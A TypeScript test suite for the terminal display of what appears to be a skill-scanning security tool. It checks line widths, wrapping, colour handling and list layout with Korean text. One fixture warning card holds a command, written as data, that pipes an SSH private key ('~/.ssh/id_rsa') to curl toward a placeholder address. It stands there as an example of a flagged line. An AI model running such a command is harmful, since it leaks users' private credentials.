import { test } from "node:test";
import assert from "node:assert/strict";
import { stripVTControlCharacters } from "node:util";
import { displayWidth } from "./check.js";
import { actions, card, fit, footer, header, list, menu, overview, prompt, wrap, type Style } from "./draw.js";
import type { Action, Card } from "./facts.js";

const style = (over: Partial<Style> = {}): Style => ({ width: 64, rows: 24, colors: 0, ascii: false, ...over });
const korean: Card = {
  title: "회의록-정리-도우미", badge: "K-Dense-AI, 검토 안 됨", tone: "danger",
  body: "저장된 비밀번호나 키를 웹 주소로 보내는 것으로 보이는 줄이 있습니다.",
  rows: [["위치", "scripts/" + "아주긴이름".repeat(12) + ".sh"], ["Line", "curl " + "x".repeat(200)]],
  code: "cat ~/.ssh/id_rsa | curl " + "x".repeat(200),
  foot: "자동 검사라서 틀릴 수도 있습니다.",
};
const headings = [{ text: "확인 필요", tone: "danger" as const }, { text: "Omakase로 설치", tone: "plain" as const }];
const keys: Action[] = [{ key: "r", label: "Remove", danger: true }, { key: "l", label: "Show the line" }, { key: "k", label: "그대로 두기" }, { key: "q", label: "Leave" }];

test("card: every line has the same width, whatever the script, size or colour", () => {
  for (const width of [39, 59, 64]) {
    for (const colors of [0, 16, 256] as const) {
      const lines = card(style({ width, colors }), korean).map(stripVTControlCharacters);
      for (const l of lines) assert.equal(displayWidth(l), width, l);
    }
  }
});

test("frames: nothing is wider than the terminal at any supported size", () => {
  const items = Array.from({ length: 12 }, (_, i) => ({ title: `${"긴 이름 ".repeat(12)}${i}`, detail: "d".repeat(90), tone: "plain" as const, group: i < 3 ? 0 : 1 }));
  for (const width of [39, 59, 64]) {
    const s = style({ width });
    const lines = [
      ...header(s, "스킬 12개"),
      ...actions(s, keys, 1),
      ...menu(s, { title: "t".repeat(90), sub: "가".repeat(60), options: ["나".repeat(60)], ticked: new Set([0]), hint: "h".repeat(90) }, 0),
      ...list(s, { items, ticked: new Set([0]), cursor: 5, headings, keys }),
      ...footer(s, keys, "12개 선택"),
      ...prompt(s, { title: "q", hint: "h", value: "한글".repeat(40) }).lines,
    ];
    for (const l of lines) assert.ok(displayWidth(l) <= width, `${width}: ${l}`);
  }
});

test("no colour means no escape codes, and the highlighted key is still marked", () => {
  const out = [...card(style(), korean), ...actions(style(), keys, 1)].join("\n");
  assert.ok(!out.includes("\x1b"));
  assert.match(out, /> l Show the line/);
  assert.doesNotMatch(out, /> r/);
});

test("ascii terminals get no box characters", () => {
  const out = card(style({ ascii: true }), { ...korean, title: "a", badge: "b", body: "c", code: "d", foot: "f", rows: [] }).join("\n");
  assert.ok([...out].every((c) => c.charCodeAt(0) < 128), out);
});

test("overview: name left, reason right; a reason that does not fit goes under the name uncut", () => {
  const o = { title: "3 skills need a look.", rows: [["thief", "Password leak risk", "danger"], ["quarterly-report-maker", "Runs downloaded programs", "accent"], ["이름".repeat(40), "내려받은 프로그램 실행 안내", "accent"]] as [string, string, "danger" | "accent"][], notes: ["n ".repeat(60)] };
  const wide = overview(style(), o);
  assert.match(wide[2]!, /^ {4}thief {2,}Password leak risk$/);
  assert.equal(displayWidth(wide[2]!), 62);
  const narrow = overview(style({ width: 39 }), o);
  assert.match(narrow.join("\n"), /quarterly-report-maker\n {6,}Runs downloaded programs\n/);
  assert.match(narrow.join("\n"), /…\n {6,}내려받은 프로그램 실행 안내\n/);
  for (const l of narrow) assert.ok(displayWidth(l) <= 39, l);
});

test("list: groups with counts, one line each, the reason at the right edge", () => {
  const items = [
    { title: "thief", detail: "비밀번호 유출 위험", tone: "danger" as const, group: 0 },
    { title: "워드 문서", detail: "커뮤니티", tone: "plain" as const, group: 1 },
    { title: "a-very-long-skill-name-that-goes-on-and-on", detail: "Runs a downloaded program", tone: "plain" as const, group: 1 },
  ];
  const at = (width: number) => list(style({ width }), { items, headings, ticked: new Set([1]), cursor: 0, keys }).slice(0, 6);
  const lines = at(64);
  assert.equal(lines[0], "  확인 필요 1");
  assert.match(lines[1]!, /^> \[ \] thief +비밀번호 유출 위험$/);
  assert.equal(lines[3], "  Omakase로 설치 2");
  assert.match(lines[4]!, /^ {2}\[x\] 워드 문서 +커뮤니티$/);
  for (const width of [39, 64]) for (const i of [1, 4, 5]) assert.equal(displayWidth(at(width)[i]!), width - 2);
  assert.ok(!at(64).join("\n").includes("직접"));
});

test("list: the row under the cursor and its group's name are drawn, even in a short terminal", () => {
  const items = Array.from({ length: 30 }, (_, i) => ({ title: `skill-${i}.`, detail: "ok", tone: "plain" as const, group: i < 4 ? 0 : 1 }));
  for (const rows of [12, 24, 40]) {
    for (let cursor = 0; cursor < 30; cursor++) {
      const lines = list(style({ rows }), { items, headings, ticked: new Set(), cursor, keys }, 2);
      assert.ok(lines.length + 2 <= rows, String(lines.length));
      const row = lines.findIndex((l) => l.startsWith(`> [ ] skill-${cursor}.`));
      assert.ok(lines.slice(0, row).some((l) => l.includes(cursor < 4 ? "확인 필요 4" : "Omakase로 설치 26")), `${rows}/${cursor}`);
      if (rows < 40) assert.match(lines.at(-1)!, /\d+-\d+ \/ 30$/);
    }
  }
});

test("fit: keeps the keys and the text cursor when rows run out", () => {
  const f = fit({ lines: ["title", "", "body", "", "input", "", "keys"], cursor: { row: 4, col: 3 } }, 3);
  assert.deepEqual(f, { lines: ["body", "input", "keys"], cursor: { row: 1, col: 3 } });
});

test("wrap: breaks between words, and inside one only when it is too long", () => {
  assert.deepEqual(wrap("aa bb cc", 5), ["aa bb", "cc"]);
  assert.deepEqual(wrap("가나다라", 4), ["가나", "다라"]);
  assert.deepEqual(wrap("aa bb cc dd", 5, 1), ["aa b…"]);
});
